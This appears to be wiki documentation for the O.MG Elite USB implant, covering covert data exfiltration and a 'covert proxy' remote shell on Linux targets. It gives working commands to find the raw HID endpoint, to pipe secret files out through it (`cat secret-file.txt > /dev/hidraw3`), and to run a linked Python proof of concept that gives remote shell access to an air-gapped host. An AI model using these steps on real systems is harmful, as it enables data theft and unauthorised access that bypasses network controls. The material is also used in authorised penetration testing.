## Linux: Covert Exfiltration ##
If your target is a Linux host, after [`configuration of the HIDX settings`](https://github.com/O-MG/O.MG-Firmware/wiki/Elite-Early-Access#hidx-to-file), exfiltrating data is as easy as piping output to the OMG device. Depending on the distro, elevated privileges may be required. After inserting the OMG device, you have to identify the endpoint: ```dmesg|grep hidraw|grep hiddev|grep input2|tail -n1|awk -F ',' '{print $2}'|awk -F ':' '{print $1}'```. Depending on the output, exfiltration of output or messages can be achieved by piping it to the defined endpoint, find a few examples below: 
- `echo output > /dev/hidraw3`
- `cat secret-file.txt > /dev/hidraw3`

## Linux: Covert Proxy ##
A remote shell like experience can be achieved using the O.MGs Covert Proxy method, after the correct [`configuration of HIDX settings and the setup of the listening host`](https://github.com/O-MG/O.MG-Firmware/wiki/Elite-Early-Access#configure-hidx-for-proxy).
#### Identifying the endpoint ####

After plugging in your OMG Device you must identify the HID Endpoint to use. Setting a specific VID/PID can help with this identification and can be used to automate the process. These instructions demonstrate how to manually identify the device.

On Linux you can run the `dmesg` command to identify which HID Device:
![HID Device Mapping](https://i.imgur.com/fUlsnck.png)
OMG Elite devices come with three HID endpoints, the HID endpoint you want to pick the last device listed in the logs. In this example _0003:D3C0:D34d.033_ identifies as raw HID device `hidraw3`. Make sure to identify which device it is as different targets may have existing raw HID devices. 

For these examples, we will be using `/dev/hidraw3`. 

#### Remote Shell in Action ####

A proof of concept is provided in the [`tools/HIDX`](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX) folder which provides an example of how to establish a bi-directional connection. Using the example code [universal-hidxpayload.py](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/universal-hidxpayload.py) you can create a bi-directional connection allowing full access into a host not connected to the same network as yourself. 

To launch you need python3, no other dependencies are required at this time. Run the following command with the appropriate hid endpoint.  

```bash
python3 universal-hidxpayload.py /dev/hidraw3
```

_This requires **pyusb** and **libusb** (either via pip3 install libusb_package or libusb1.0 library on your system)_

When running `universal-hidxpayload.py` without any endpoint defined, it tries to use the correct one automatically.
You should see the following a output if successful:
```
Attempting to find Device: V=54208,P=54093
debug: listening for data
debug: listening for data
```
When successful, you are then able to insteract with the target remotely, using known shell commands: